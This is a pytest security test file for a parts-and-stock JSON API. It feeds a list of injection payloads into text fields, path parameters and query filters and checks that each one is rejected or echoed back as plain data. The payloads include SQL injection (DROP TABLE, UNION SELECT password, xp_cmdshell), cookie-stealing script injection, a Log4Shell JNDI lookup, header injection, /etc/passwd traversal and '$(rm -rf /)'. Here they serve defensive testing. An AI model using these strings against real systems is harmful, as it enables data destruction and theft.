"""SQL-style and script injection strings in every free-text input.

The API is JSON-only and stores values as data. Each payload must produce a clean
4xx or a 2xx that echoes the value verbatim, never a 500 and never HTML.
"""

from __future__ import annotations

from urllib.parse import quote

import pytest

from _sec import CONSENT, FACTORY_ID, P, PART_ID, SUPPLIER_ID, consented, idem

PAYLOADS = [
    "' OR '1'='1",
    "'; DROP TABLE stock;--",
    "1 UNION SELECT password FROM users--",
    "\" OR \"\"=\"",
    "admin'--",
    "1; EXEC xp_cmdshell('dir')--",
    "' OR 1=1; --",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "\"><svg/onload=alert(1)>",
    "javascript:alert(document.cookie)",
    "{{7*7}}",
    "${jndi:ldap://example.invalid/a}",
    "a\r\nSet-Cookie: session=1",
    "\x00hidden",
    "%00%0a",
    "../../../etc/passwd",
    "$(rm -rf /)",
    "बेयरिंग 6205 <b>x</b>",
    "x" * 500,
]

ALLOWED_STATUS = {200, 201, 400, 404, 409}


def _stock(**overrides) -> dict:
    body = {
        "supplier_id": SUPPLIER_ID,
        "raw_name": "Bearing 6205 2RS",
        "qty_raw": "4",
        "unit_raw": "nos",
        "part_number_raw": "6205-2RS",
        "spec_raw": "bore 25 od 52 w 15",
        "source": "app",
    }
    body.update(overrides)
    return body


def _request(**overrides) -> dict:
    body = {"factory_id": FACTORY_ID, "part_query": "bearing 6205",
            "qty_needed": 2, "urgency": "line_down"}
    body.update(overrides)
    return body


def _assert_safe(resp, allowed: set) -> None:
    assert resp.status_code < 500, f"server error {resp.status_code}: {resp.text[:300]}"
    assert resp.status_code in allowed, resp.text[:300]
    assert resp.headers["content-type"].startswith("application/json")
    resp.json()  # must be parseable JSON, never an HTML error page


def _make_request(client) -> str:
    resp = client.post(f"{P}/requests", json=_request(), headers=consented())
    assert resp.status_code == 201, resp.text
    return resp.json()["id"]


FIELD_CASES = [
    "match.text", "stock.raw_name", "stock.qty_raw", "stock.unit_raw",
    "stock.part_number_raw", "stock.spec_raw", "requests.part_query",
    "parts.q", "import.text", "transition.actor", "transition.note",
]


def _send(client, field: str, payload: str, request_id: str):
    if field == "match.text":
        return client.post(f"{P}/parts/match", json={"text": payload}), {200, 400}
    if field.startswith("stock."):
        key = field.split(".", 1)[1]
        return client.post(f"{P}/stock", json=_stock(**{key: payload})), {201, 400}
    if field == "requests.part_query":
        return client.post(f"{P}/requests", json=_request(part_query=payload),
                           headers=consented()), {201, 400}
    if field == "parts.q":
        return client.get(f"{P}/parts", params={"q": payload}), {200, 400}
    if field == "import.text":
        return client.post(f"{P}/stock/import",
                           json={"supplier_id": SUPPLIER_ID, "text": payload}, headers=CONSENT), {200, 400}
    if field == "transition.actor":
        return client.post(f"{P}/requests/{request_id}/transition",
                           json={"to": "cancelled", "actor": payload, "note": "sec"}), {200, 409, 400}
    if field == "transition.note":
        return client.post(f"{P}/requests/{request_id}/transition",
                           json={"to": "cancelled", "actor": "sec-tester", "note": payload}), {200, 409, 400}
    raise AssertionError(field)


@pytest.mark.parametrize("field", FIELD_CASES)
@pytest.mark.parametrize("payload", PAYLOADS, ids=lambda p: repr(p[:24]))
def test_injection_payload_in_text_field_is_safe(sec_client, field, payload):
    request_id = _make_request(sec_client)
    resp, allowed = _send(sec_client, field, payload, request_id)
    _assert_safe(resp, allowed)


@pytest.mark.parametrize("payload", PAYLOADS[:8], ids=lambda p: repr(p[:24]))
def test_injection_echoed_verbatim_as_data_not_executed(sec_client, payload):
    """A stored script or SQL string comes back as the same literal text."""
    resp = sec_client.post(f"{P}/parts/match", json={"text": payload})
    _assert_safe(resp, {200, 400})
    if resp.status_code == 200:
        assert resp.json()["text"] == payload.strip()

    resp = sec_client.post(f"{P}/stock", json=_stock(raw_name=payload))
    _assert_safe(resp, {201, 400})
    if resp.status_code == 201:
        assert resp.json()["raw_name"] == payload.strip()


@pytest.mark.parametrize("payload", PAYLOADS[:6], ids=lambda p: repr(p[:24]))
def test_injection_in_path_parameter_is_404_not_500(sec_client, payload):
    resp = sec_client.get(f"{P}/requests/{quote(payload, safe='')}")
    _assert_safe(resp, {400, 404})


@pytest.mark.parametrize("payload", PAYLOADS[:6], ids=lambda p: repr(p[:24]))
def test_injection_in_query_filters_is_safe(sec_client, payload):
    _assert_safe(sec_client.get(f"{P}/requests", params={"factory_id": payload}), {200, 400, 404})
    _assert_safe(sec_client.get(f"{P}/suppliers", params={"cluster_id": payload}), {200, 400, 404})
    _assert_safe(sec_client.get(f"{P}/requests", params={"status": payload}), {400})
